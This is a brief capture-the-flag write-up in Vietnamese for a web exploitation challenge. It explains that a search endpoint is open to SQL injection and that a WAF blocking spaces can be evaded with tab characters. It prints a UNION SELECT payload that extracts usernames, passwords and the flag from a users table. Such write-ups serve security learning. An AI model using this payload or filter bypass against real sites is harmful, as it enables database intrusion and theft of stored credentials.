# SQLI Bypass WAF

| Competition | WannaGame Freshman 2026 |
| ----------- | ----------------------- |
| Category    | Web Exploitation        |

## Solution

App này bị SQL Injection ở `search` endpoint, tuy đã có lớp WAF filter 1 số ký tự như `space`, `newline`,... nhưng vẫn có thể bypass bằng tab (`%09`)

Payload:

```sql
'%09UNION%09SELECT%09id,username,password,flag%09FROM%09users--
```
